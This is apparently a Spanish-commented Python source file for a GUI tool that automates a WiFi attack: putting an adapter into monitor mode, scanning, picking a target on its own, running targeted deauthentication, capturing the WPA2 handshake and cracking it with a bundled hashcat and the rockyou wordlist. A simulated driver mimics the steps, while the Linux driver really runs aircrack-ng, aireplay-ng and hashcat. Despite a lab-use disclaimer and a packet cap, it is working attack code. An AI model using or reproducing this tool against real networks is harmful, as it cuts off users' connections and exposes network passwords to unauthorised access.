"""
Drivers del motor. Cada driver implementa el pipeline por PASOS (metodos
async) y va 'emitiendo' eventos del contrato mediante `emit(event)`.

- SimulatedDriver: no toca hardware. Desarrollo de la GUI en cualquier SO.
- LinuxDriver: ejecuta las herramientas REALES (airmon-ng, airodump-ng,
  aireplay-ng, hcxpcapngtool, hashcat) por subproceso. Solo en Linux, con
  root y una antena compatible.

Uso exclusivo en entorno controlado y autorizado.
"""
from __future__ import annotations

import asyncio
import os
import random
import re
import shutil
import sys
import tempfile
from typing import Any, Awaitable, Callable

import contract as C

Emit = Callable[[dict], Awaitable[None]]

SCAN_SECONDS = 15
DEAUTH_LIMIT = 10                        # paquetes por rafaga (laboratorio)
DEAUTH_ROUNDS = 6                        # rondas de deauth dirigido
HANDSHAKE_TIMEOUT = 60
DEFAULT_WORDLIST = "/usr/share/wordlists/rockyou.txt"
_IS_WIN = sys.platform.startswith("win")


def bundled(rel: str) -> str:
    """Ruta a un recurso incrustado (PyInstaller) o del repo en desarrollo."""
    base = getattr(sys, "_MEIPASS", None)
    if base:
        return os.path.join(base, rel)
    return os.path.normpath(
        os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "packaging", rel))


def hashcat_path() -> str | None:
    """hashcat incrustado (principal) o, si no, el del PATH. Multiplataforma:
    en Windows usa hashcat.exe; en Linux/mac hashcat.bin (o hashcat)."""
    names = ["hashcat.exe"] if _IS_WIN else ["hashcat.bin", "hashcat"]
    for n in names:
        cand = bundled(os.path.join("tools", "hashcat", n))
        if os.path.isfile(cand):
            return cand
    return shutil.which("hashcat")


def hcx_path() -> str | None:
    """hcxpcapngtool incrustado o del PATH (convierte .cap -> .hc22000)."""
    exe = "hcxpcapngtool.exe" if _IS_WIN else "hcxpcapngtool"
    cand = bundled(os.path.join("tools", "hcx", exe))
    if os.path.isfile(cand):
        return cand
    return shutil.which("hcxpcapngtool")


def default_wordlist() -> str:
    """Diccionario pequeno incrustado por defecto."""
    cand = bundled(os.path.join("wordlists", "default.txt"))
    return cand if os.path.isfile(cand) else DEFAULT_WORDLIST


def ask_open_file(title: str, patterns: list[tuple[str, str]]) -> str | None:
    """Dialogo nativo (Tkinter) para elegir un archivo. Devuelve la ruta o None."""
    try:
        import tkinter as tk
        from tkinter import filedialog
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        path = filedialog.askopenfilename(title=title, filetypes=patterns)
        root.destroy()
        return path or None
    except Exception:  # noqa: BLE001
        return None


class BaseDriver:
    """Estado compartido + orquestacion (run_auto). Las subclases implementan los pasos."""

    name = "base"

    def __init__(self) -> None:
        self.iface = "wlan0"
        self.mon = "wlan0mon"
        self.target: dict[str, Any] | None = None
        self.networks: list[dict[str, Any]] = []
        self.hs_file: str | None = None
        self.wordlist: str | None = None   # diccionario elegido (None = por defecto)
        self._stop = False
        self._monitor_ready = False
        self._procs: list[asyncio.subprocess.Process] = []

    # -- orquestacion automatica (cmd.start) --------------------------------
    async def run_auto(self, emit: Emit, iface: str = "wlan0") -> None:
        self._stop = False
        self.iface = iface
        if not await self.detect_adapter(emit):
            return
        if self._stop:
            return
        if not await self.start_monitor(emit):
            return
        self._monitor_ready = True
        if self._stop:
            return
        await self.scan(emit, SCAN_SECONDS)
        if self._stop:
            return
        tgt = self._auto_target()
        if not tgt:
            await emit(C.ev_error("No se encontró una red objetivo adecuada.", "target"))
            await emit(C.ev_step_status("target", "warn"))
            return
        await self.select_target(emit, tgt["bssid"], tgt["channel"])
        if self._stop:
            return
        await self.capture_and_deauth(emit)
        if self._stop:
            return
        await self.crack(emit, DEFAULT_WORDLIST, 22000)

    async def prepare_and_scan(self, emit: Emit, iface: str = "wlan0") -> None:
        """Escaneo manual: asegura antena + monitor la primera vez, luego escanea."""
        self.iface = iface
        if not self._monitor_ready:
            if not await self.detect_adapter(emit):
                return
            if self._stop or not await self.start_monitor(emit):
                return
            self._monitor_ready = True
        if self._stop:
            return
        await self.scan(emit)

    def _auto_target(self) -> dict[str, Any] | None:
        """Elige el mejor objetivo: WPA2 con clientes y buena señal."""
        if not self.networks:
            return None
        def score(n: dict[str, Any]) -> tuple:
            wpa2 = "WPA2" in (n.get("encryption") or "")
            return (wpa2, n.get("clients", 0), n.get("signal", -100))
        return sorted(self.networks, key=score, reverse=True)[0]

    def arm(self) -> None:
        """Rearma el driver para una nueva accion tras un stop()."""
        self._stop = False

    async def stop(self) -> None:
        self._stop = True
        for p in self._procs:
            try:
                p.terminate()
            except ProcessLookupError:
                pass
        self._procs.clear()

    # -- crackeo de archivo real (hashcat) — comun a todas las plataformas ---
    async def tools_status(self, emit: Emit) -> None:
        hc = hashcat_path()
        await emit(C.ev_tools_status(hc is not None, hc or "no encontrado"))

    async def list_ifaces(self, emit: Emit) -> None:
        """Por defecto (simulado/Windows): interfaces de ejemplo."""
        await emit(C.ev_ifaces_list(["wlan0", "wlan1"], True))

    async def pick_wordlist(self, emit: Emit) -> None:
        loop = asyncio.get_event_loop()
        path = await loop.run_in_executor(
            None, ask_open_file, "Elegir diccionario",
            [("Diccionarios", "*.txt *.lst *.dic *.wordlist"), ("Todos los archivos", "*.*")])
        if path:
            self.wordlist = path
            await emit(C.ev_wordlist_selected(path, os.path.basename(path)))
            await emit(C.ev_log("crack", f"Diccionario seleccionado: {os.path.basename(path)}"))
        else:
            await emit(C.ev_log("crack", "Selección de diccionario cancelada.", "warn"))

    async def pick_capture(self, emit: Emit) -> None:
        loop = asyncio.get_event_loop()
        path = await loop.run_in_executor(
            None, ask_open_file, "Abrir captura para crackear",
            [("Capturas/handshakes", "*.cap *.pcap *.pcapng *.hc22000 *.22000"),
             ("Todos los archivos", "*.*")])
        if not path:
            await emit(C.ev_log("crack", "Apertura de captura cancelada.", "warn"))
            return
        await emit(C.ev_log("crack", f"Captura: {os.path.basename(path)}"))
        await self.crack_file(emit, path, self.wordlist or default_wordlist())

    async def crack_file(self, emit: Emit, cap_path: str, wordlist: str) -> None:
        await emit(C.ev_step_status("crack", "running"))
        wordlist = wordlist or self.wordlist or default_wordlist()
        hc = hashcat_path()
        if not hc:
            await emit(C.ev_error("hashcat no está disponible en este ejecutable.", "crack"))
            await emit(C.ev_step_status("crack", "error"))
            return

        workdir = tempfile.mkdtemp(prefix="sls_crack_")
        ext = os.path.splitext(cap_path)[1].lower()
        hc22000 = cap_path
        if ext in (".cap", ".pcap", ".pcapng"):
            tool = hcx_path()
            if not tool:
                await emit(C.ev_error("Para .cap hace falta hcxpcapngtool; importa un .hc22000.", "crack"))
                await emit(C.ev_step_status("crack", "error"))
                return
            hc22000 = os.path.join(workdir, "hs.hc22000")
            await self._sh(emit, "crack", f'"{tool}" -o "{hc22000}" "{cap_path}"')
            if not os.path.exists(hc22000):
                await emit(C.ev_error("No se pudo convertir la captura a hashcat.", "crack"))
                await emit(C.ev_step_status("crack", "error"))
                return

        if not os.path.exists(wordlist):
            await emit(C.ev_log("crack", f"Aviso: no existe el diccionario {wordlist}.", "warn"))
        await emit(C.ev_log("crack", f"Diccionario: {os.path.basename(wordlist)}"))

        potfile = os.path.join(workdir, "out.txt")
        cmd = (f'"{hc}" -m 22000 --status --status-timer 2 --machine-readable '
               f'--potfile-disable -o "{potfile}" "{hc22000}" "{wordlist}"')
        await emit(C.ev_command_exec("crack", cmd))
        # hashcat busca ./OpenCL/ y sus kernels en el directorio de trabajo:
        # lo ejecutamos DESDE su propia carpeta.
        proc = await asyncio.create_subprocess_shell(
            cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT,
            cwd=os.path.dirname(hc))
        self._procs.append(proc)
        assert proc.stdout is not None
        async for raw in proc.stdout:
            if self._stop:
                break
            line = raw.decode(errors="replace").strip()
            pct, speed = _parse_hashcat_status(line)
            if pct is not None:
                await emit(C.ev_crack_progress(pct, speed or "?", "?"))
        await proc.wait()
        if proc in self._procs:
            self._procs.remove(proc)

        password = _read_cracked(potfile)
        await emit(C.ev_crack_result(password is not None, password))
        await emit(C.ev_step_status("crack", "ok" if password else "warn"))

    # -- pasos (a implementar por cada subclase) ----------------------------
    async def detect_adapter(self, emit: Emit) -> bool: ...
    async def start_monitor(self, emit: Emit) -> bool: ...
    async def scan(self, emit: Emit, seconds: int = SCAN_SECONDS) -> None: ...
    async def select_target(self, emit: Emit, bssid: str, channel: int) -> None: ...
    async def capture_and_deauth(self, emit: Emit, station: str | None = None,
                                 packets: int = DEAUTH_LIMIT) -> None: ...
    async def crack(self, emit: Emit, wordlist: str, mode: int) -> None: ...


# ===========================================================================
#  SIMULADO
# ===========================================================================
class SimulatedDriver(BaseDriver):
    name = "simulado"

    FAKE = [
        {"bssid": "AA:BB:CC:11:22:33", "essid": "LAB_Router", "channel": 6,
         "signal": -42, "encryption": "WPA2", "clients": 2, "wps": False},
        {"bssid": "DE:AD:BE:EF:00:01", "essid": "Pruebas-5G", "channel": 36,
         "signal": -61, "encryption": "WPA3", "clients": 0, "wps": False},
        {"bssid": "C0:FF:EE:12:34:56", "essid": "IoT_Viejo", "channel": 1,
         "signal": -70, "encryption": "WPA2", "clients": 1, "wps": True},
    ]

    async def detect_adapter(self, emit: Emit) -> bool:
        await emit(C.ev_command_exec("adapter", f"airmon-ng  # buscando {self.iface}"))
        await emit(C.ev_step_status("adapter", "running"))
        await emit(C.ev_log("adapter", f"Antena detectada en {self.iface} (chipset compatible)."))
        await asyncio.sleep(0.7)
        await emit(C.ev_step_status("adapter", "ok"))
        return True

    async def start_monitor(self, emit: Emit) -> bool:
        self.mon = f"{self.iface}mon"
        await emit(C.ev_command_exec("monitor", f"sudo airmon-ng start {self.iface}"))
        await emit(C.ev_step_status("monitor", "running"))
        await asyncio.sleep(0.7)
        await emit(C.ev_log("monitor", f"Modo monitor activado: {self.mon}."))
        await emit(C.ev_step_status("monitor", "ok"))
        return True

    async def scan(self, emit: Emit, seconds: int = SCAN_SECONDS) -> None:
        await emit(C.ev_command_exec("scan", f"sudo airodump-ng {self.mon}"))
        await emit(C.ev_step_status("scan", "running"))
        await emit(C.ev_log("scan", "Escaneando el aire…"))
        await asyncio.sleep(1.2)
        self.networks = [dict(n) for n in self.FAKE]
        await emit(C.ev_scan_update(self.networks))
        await emit(C.ev_log("scan", f"{len(self.networks)} redes encontradas."))
        await emit(C.ev_step_status("scan", "ok"))

    async def select_target(self, emit: Emit, bssid: str, channel: int) -> None:
        self.target = next((n for n in self.networks if n["bssid"] == bssid),
                           {"bssid": bssid, "channel": channel, "essid": "?"})
        await emit(C.ev_command_exec(
            "target",
            f"airodump-ng -c {channel} --bssid {bssid} -w captura {self.mon}"))
        await emit(C.ev_step_status("target", "running"))
        await emit(C.ev_log("target", f"Objetivo: {self.target.get('essid')} ({bssid})."))
        await asyncio.sleep(0.6)
        await emit(C.ev_step_status("target", "ok"))

    async def capture_and_deauth(self, emit: Emit, station: str | None = None,
                                 packets: int = DEAUTH_LIMIT) -> None:
        bssid = self.target["bssid"] if self.target else "AA:BB:CC:11:22:33"
        await emit(C.ev_step_status("handshake", "running"))
        await emit(C.ev_log("handshake", "Esperando a que un cliente se reconecte…"))
        await asyncio.sleep(0.8)
        await emit(C.ev_command_exec(
            "deauth", f"sudo aireplay-ng --deauth {packets} -a {bssid} {self.mon}"))
        await emit(C.ev_step_status("deauth", "running"))
        await emit(C.ev_log("deauth", f"Enviando {packets} paquetes deauth (límite de laboratorio)."))
        await asyncio.sleep(0.8)
        await emit(C.ev_step_status("deauth", "ok", f"límite {packets} paquetes"))
        self.hs_file = "captura-01.cap"
        await emit(C.ev_handshake(bssid, self.hs_file))
        await emit(C.ev_log("handshake", "WPA handshake capturado."))
        await emit(C.ev_step_status("handshake", "ok"))

    async def crack(self, emit: Emit, wordlist: str, mode: int) -> None:
        await emit(C.ev_command_exec("crack", f"hashcat -m {mode} handshake.hc22000 rockyou.txt"))
        await emit(C.ev_step_status("crack", "running"))
        for pct in range(0, 101, 20):
            if self._stop:
                return
            await emit(C.ev_crack_progress(pct, f"{random.randint(180, 320)} kH/s", f"{(100 - pct) // 10}s"))
            await asyncio.sleep(0.5)
        await emit(C.ev_crack_result(True, "lab-password-2024"))
        await emit(C.ev_log("crack", "Clave encontrada (entorno de laboratorio)."))
        await emit(C.ev_step_status("crack", "ok"))


# ===========================================================================
#  WINDOWS: captura simulada (el SO no permite monitor) + CRACKEO REAL (hashcat)
# ===========================================================================
class WindowsDriver(SimulatedDriver):
    name = "windows"
    # Hereda de SimulatedDriver (escaneo/handshake/crackeo del pipeline = demo)
    # y de BaseDriver el crackeo REAL de archivos: pick_wordlist / pick_capture /
    # crack_file con hashcat incrustado. En Windows no hay captura real; el
    # crackeo de verdad se hace sobre una captura importada (.hc22000/.cap).


# ===========================================================================
#  LINUX REAL
# ===========================================================================
class LinuxDriver(BaseDriver):
    name = "linux"

    def __init__(self) -> None:
        super().__init__()
        self.workdir = tempfile.mkdtemp(prefix="sls_")
        self.scan_prefix = os.path.join(self.workdir, "scan")
        self.hs_prefix = os.path.join(self.workdir, "hs")

    # -- utilidades ---------------------------------------------------------
    def _which(self, *tools: str) -> list[str]:
        return [t for t in tools if shutil.which(t) is None]

    async def _sh(self, emit: Emit, step, cmd: str) -> tuple[int, str]:
        """Ejecuta un comando corto y transmite su salida como logs."""
        await emit(C.ev_command_exec(step, cmd))
        proc = await asyncio.create_subprocess_shell(
            cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
        self._procs.append(proc)
        out: list[str] = []
        assert proc.stdout is not None
        async for raw in proc.stdout:
            line = raw.decode(errors="replace").rstrip()
            if line:
                out.append(line)
                await emit(C.ev_log(step, line))
        await proc.wait()
        if proc in self._procs:
            self._procs.remove(proc)
        return proc.returncode or 0, "\n".join(out)

    async def _spawn(self, step, cmd: str) -> asyncio.subprocess.Process:
        """Lanza un proceso en segundo plano (airodump continuo)."""
        proc = await asyncio.create_subprocess_shell(
            cmd, stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL)
        self._procs.append(proc)
        return proc

    async def _kill(self, proc: asyncio.subprocess.Process) -> None:
        try:
            proc.terminate()
            await asyncio.wait_for(proc.wait(), timeout=3)
        except (ProcessLookupError, asyncio.TimeoutError):
            try:
                proc.kill()
            except ProcessLookupError:
                pass
        if proc in self._procs:
            self._procs.remove(proc)

    # -- pasos --------------------------------------------------------------
    async def list_ifaces(self, emit: Emit) -> None:
        """Interfaces WiFi reales via 'iw dev' (fallback a /sys/class/net)."""
        names: list[str] = []
        try:
            proc = await asyncio.create_subprocess_shell(
                "iw dev", stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
            out, _ = await proc.communicate()
            for line in out.decode(errors="replace").splitlines():
                line = line.strip()
                if line.startswith("Interface "):
                    names.append(line.split(None, 1)[1].strip())
        except OSError:
            pass
        if not names:
            import glob as _glob
            for p in _glob.glob("/sys/class/net/*/wireless"):
                names.append(p.split("/")[-2])
        await emit(C.ev_ifaces_list(names or ["wlan0"], False))

    async def detect_adapter(self, emit: Emit) -> bool:
        await emit(C.ev_step_status("adapter", "running"))
        missing = self._which("airmon-ng", "airodump-ng", "aireplay-ng")
        if missing:
            await emit(C.ev_error(f"Faltan herramientas: {', '.join(missing)}. Instala aircrack-ng.", "adapter"))
            await emit(C.ev_step_status("adapter", "error"))
            return False
        if os.geteuid() != 0:  # type: ignore[attr-defined]
            await emit(C.ev_error("Hace falta root (sudo) para modo monitor.", "adapter"))
            await emit(C.ev_step_status("adapter", "error"))
            return False
        rc, out = await self._sh(emit, "adapter", "iw dev")
        if self.iface not in out:
            await emit(C.ev_log("adapter", f"Aviso: no veo {self.iface} en 'iw dev'.", "warn"))
        await emit(C.ev_step_status("adapter", "ok"))
        return True

    async def start_monitor(self, emit: Emit) -> bool:
        await emit(C.ev_step_status("monitor", "running"))
        await self._sh(emit, "monitor", "airmon-ng check kill")
        await self._sh(emit, "monitor", f"airmon-ng start {self.iface}")
        # Detecta la interfaz que REALMENTE quedó en modo monitor. Algunos chips
        # (p.ej. MT7601U) NO crean 'wlan0mon': dejan la propia 'wlan0' en monitor.
        self.mon = await self._find_monitor_iface() or f"{self.iface}mon"
        await emit(C.ev_log("monitor", f"Interfaz monitor: {self.mon}"))
        await emit(C.ev_step_status("monitor", "ok"))
        return True

    async def _find_monitor_iface(self) -> str | None:
        """Lee 'iw dev' y devuelve la interfaz en modo monitor (prioriza la que
        contiene el nombre base de la antena, p.ej. wlan0mon o wlan0)."""
        try:
            proc = await asyncio.create_subprocess_shell(
                "iw dev", stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
            out, _ = await proc.communicate()
        except OSError:
            return None
        cur: str | None = None
        monitors: list[str] = []
        for line in out.decode(errors="replace").splitlines():
            s = line.strip()
            if s.startswith("Interface "):
                cur = s.split(None, 1)[1].strip()
            elif s == "type monitor" and cur:
                monitors.append(cur)
        if not monitors:
            return None
        base = self.iface.replace("mon", "")
        for m in monitors:
            if base in m:
                return m
        return monitors[0]

    async def scan(self, emit: Emit, seconds: int = SCAN_SECONDS) -> None:
        await emit(C.ev_step_status("scan", "running"))
        for f in list(_glob_prefix(self.scan_prefix)):
            try:
                os.remove(f)
            except OSError:
                pass
        cmd = f"airodump-ng --output-format csv --write-interval 1 -w {self.scan_prefix} {self.mon}"
        await emit(C.ev_command_exec("scan", cmd))
        proc = await self._spawn("scan", cmd)
        waited = 0
        while waited < seconds and not self._stop:
            await asyncio.sleep(2)
            waited += 2
            nets = _parse_airodump_csv(f"{self.scan_prefix}-01.csv")
            if nets:
                self.networks = nets
                await emit(C.ev_scan_update(nets))
        await self._kill(proc)
        await emit(C.ev_log("scan", f"{len(self.networks)} redes encontradas."))
        await emit(C.ev_step_status("scan", "ok"))

    async def select_target(self, emit: Emit, bssid: str, channel: int) -> None:
        self.target = next((n for n in self.networks if n["bssid"].upper() == bssid.upper()),
                           {"bssid": bssid, "channel": channel, "essid": "?"})
        await emit(C.ev_step_status("target", "running"))
        await emit(C.ev_log("target", f"Objetivo: {self.target.get('essid')} ({bssid}) canal {channel}."))
        await emit(C.ev_step_status("target", "ok"))

    async def capture_and_deauth(self, emit: Emit, station: str | None = None,
                                 packets: int = DEAUTH_LIMIT) -> None:
        if not self.target:
            await emit(C.ev_error("No hay objetivo seleccionado.", "handshake"))
            await emit(C.ev_step_status("handshake", "error"))
            return
        bssid = self.target["bssid"]
        ch = self.target["channel"]
        packets = min(packets, DEAUTH_LIMIT)  # tope de laboratorio

        await emit(C.ev_step_status("handshake", "running"))
        for f in list(_glob_prefix(self.hs_prefix)):
            try:
                os.remove(f)
            except OSError:
                pass
        cap_cmd = f"airodump-ng -c {ch} --bssid {bssid} -w {self.hs_prefix} {self.mon}"
        await emit(C.ev_command_exec("handshake", cap_cmd))
        cap = await self._spawn("handshake", cap_cmd)
        await asyncio.sleep(4)  # deja que airodump registre clientes

        cap_file = f"{self.hs_prefix}-01.cap"
        csv_file = f"{self.hs_prefix}-01.csv"

        # Deauth DIRIGIDO a un cliente (-c): mucho mas efectivo que broadcast,
        # sobre todo con inyeccion floja (MT7601U). Reintenta en varias rondas y
        # comprueba el handshake entre rondas.
        await emit(C.ev_step_status("deauth", "running"))
        client = station or _first_client(csv_file, bssid)
        got = False
        rounds = 0
        while not got and rounds < DEAUTH_ROUNDS and not self._stop:
            rounds += 1
            if not client:
                client = _first_client(csv_file, bssid)  # reintenta detectar cliente
            tgt = f"-c {client} " if client else ""
            await self._sh(emit, "deauth",
                           f"aireplay-ng --deauth {packets} -a {bssid} {tgt}{self.mon}")
            await emit(C.ev_log("deauth",
                                f"Deauth -> {('cliente ' + client) if client else 'broadcast (aun sin cliente)'}"))
            for _ in range(3):
                if self._stop:
                    break
                await asyncio.sleep(3)
                if await self._has_handshake(cap_file, bssid):
                    got = True
                    break
        await emit(C.ev_step_status("deauth", "ok", f"{rounds} ronda(s), {packets} paq."))
        await self._kill(cap)

        if got:
            self.hs_file = cap_file
            await emit(C.ev_handshake(bssid, cap_file))
            await emit(C.ev_log("handshake", "WPA handshake capturado."))
            await emit(C.ev_step_status("handshake", "ok"))
        else:
            await emit(C.ev_log("handshake", "No se capturó handshake (¿sin clientes conectados?).", "warn"))
            await emit(C.ev_step_status("handshake", "warn"))

    async def _has_handshake(self, cap_file: str, bssid: str) -> bool:
        """Comprueba si el .cap ya tiene handshake, SIN colgarse: aircrack-ng
        pregunta por teclado la red a atacar; le damos stdin vacío (DEVNULL) para
        que no espere, y un tope de tiempo. Lee la tabla que imprime antes."""
        if not os.path.exists(cap_file):
            return False
        proc = None
        try:
            proc = await asyncio.create_subprocess_shell(
                f"aircrack-ng {cap_file}",
                stdin=asyncio.subprocess.DEVNULL,
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
            out, _ = await asyncio.wait_for(proc.communicate(), timeout=15)
            text = out.decode(errors="replace")
        except (OSError, asyncio.TimeoutError):
            if proc is not None:
                try:
                    proc.kill()
                except ProcessLookupError:
                    pass
            return False
        # "WPA (1 handshake)", "1 handshake", "2 handshakes"... pero NO "0 handshake".
        m = re.search(r"(\d+)\s+handshake", text)
        return bool(m and int(m.group(1)) > 0)

    async def crack(self, emit: Emit, wordlist: str, mode: int) -> None:
        """Reutiliza crack_file (hashcat incrustado, convierte .cap, corre desde su carpeta)."""
        wordlist = wordlist or self.wordlist or default_wordlist()
        if not self.hs_file:
            await emit(C.ev_step_status("crack", "running"))
            await emit(C.ev_error("No hay captura con handshake para crackear.", "crack"))
            await emit(C.ev_step_status("crack", "error"))
            return
        await self.crack_file(emit, self.hs_file, wordlist)


# ---------------------------------------------------------------------------
#  Parsers (puros, faciles de testear)
# ---------------------------------------------------------------------------
def _glob_prefix(prefix: str) -> list[str]:
    import glob
    return glob.glob(prefix + "*")


def _parse_airodump_csv(path: str) -> list[dict[str, Any]]:
    """Convierte el CSV de airodump-ng en una lista de redes con nº de clientes."""
    if not os.path.exists(path):
        return []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            content = fh.read()
    except OSError:
        return []

    # Dos secciones separadas por linea en blanco: APs y estaciones.
    parts = re.split(r"\r?\n\s*\r?\n", content)
    aps_block = parts[0] if parts else ""
    sta_block = parts[1] if len(parts) > 1 else ""

    clients: dict[str, int] = {}
    for line in sta_block.splitlines()[1:]:
        cols = [c.strip() for c in line.split(",")]
        if len(cols) > 5 and cols[5]:
            bssid = cols[5].upper()
            if ":" in bssid:
                clients[bssid] = clients.get(bssid, 0) + 1

    nets: list[dict[str, Any]] = []
    for line in aps_block.splitlines()[1:]:
        cols = [c.strip() for c in line.split(",")]
        if len(cols) < 14 or ":" not in cols[0]:
            continue
        bssid = cols[0].upper()
        try:
            channel = int(cols[3]) if cols[3] else 0
        except ValueError:
            channel = 0
        try:
            signal = int(cols[8]) if cols[8] else -100
        except ValueError:
            signal = -100
        privacy = cols[5] or ""
        essid = cols[13] or "<oculto>"
        enc = "WPA3" if "WPA3" in privacy else "WPA2" if "WPA2" in privacy \
            else "WPA" if "WPA" in privacy else "WEP" if "WEP" in privacy \
            else "OPEN" if "OPN" in privacy else privacy.strip() or "?"
        nets.append({
            "bssid": bssid, "essid": essid, "channel": channel,
            "signal": signal, "encryption": enc,
            "clients": clients.get(bssid, 0),
            "wps": False,
        })
    return nets


def _first_client(csv_path: str, bssid: str) -> str | None:
    """Del CSV de airodump, devuelve la MAC de un cliente ASOCIADO al BSSID dado
    (sección de estaciones), para hacer deauth dirigido. None si no hay."""
    if not os.path.exists(csv_path):
        return None
    try:
        with open(csv_path, "r", encoding="utf-8", errors="replace") as fh:
            content = fh.read()
    except OSError:
        return None
    parts = re.split(r"\r?\n\s*\r?\n", content)
    sta_block = parts[1] if len(parts) > 1 else ""
    target = bssid.upper()
    for line in sta_block.splitlines()[1:]:
        cols = [c.strip() for c in line.split(",")]
        # Station MAC, First seen, Last seen, Power, # packets, BSSID, Probes
        if len(cols) > 5 and ":" in cols[0] and cols[5].upper() == target:
            return cols[0].upper()
    return None


def _parse_hashcat_status(line: str) -> tuple[float | None, str | None]:
    """De una linea --machine-readable de hashcat saca (porcentaje, velocidad)."""
    if "PROGRESS" not in line:
        return None, None
    toks = line.split()
    pct: float | None = None
    speed: str | None = None
    try:
        i = toks.index("PROGRESS")
        done, total = float(toks[i + 1]), float(toks[i + 2])
        if total > 0:
            pct = round(done / total * 100, 1)
    except (ValueError, IndexError):
        pass
    try:
        j = toks.index("SPEED")
        # SPEED <ndev> <h/s> <ms> [<h/s> <ms> ...]
        ndev = int(toks[j + 1])
        total_hs = sum(float(toks[j + 2 + k * 2]) for k in range(ndev))
        speed = f"{int(total_hs):,} H/s".replace(",", ".")
    except (ValueError, IndexError):
        pass
    return pct, speed


def _read_cracked(potfile: str) -> str | None:
    if not os.path.exists(potfile):
        return None
    try:
        with open(potfile, "r", encoding="utf-8", errors="replace") as fh:
            line = fh.readline().strip()
    except OSError:
        return None
    if not line:
        return None
    return line.rsplit(":", 1)[-1]  # formato hash:password
